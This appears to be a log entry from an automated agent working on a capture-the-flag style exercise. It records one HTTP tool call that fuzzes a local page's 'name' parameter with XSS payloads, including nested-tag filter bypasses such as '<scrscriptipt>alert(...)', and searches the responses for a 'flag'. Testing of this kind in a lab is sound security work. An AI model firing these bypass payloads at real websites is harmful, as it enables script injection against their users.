# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"flag","max-requests":5,"query":{"name":"{{params(p)}}"},"url":"http://127.0.0.1:32858/page","variables":{"p":["alert('XSS')","\u003cscrscriptipt\u003ealert(88,83,83)\u003c/scrscriptipt\u003e","\u003cscrscriptipt\u003eprompt('XSS')\u003c/scrscriptipt\u003e","\u003cscrscriptipt\u003econsole.log('XSS')\u003c/scrscriptipt\u003e","\u003cScrScRiPt\u003ealert('XSS')\u003c/ScRSCRIPTipt\u003e"]}},"identifier":"batch_variants"}
```

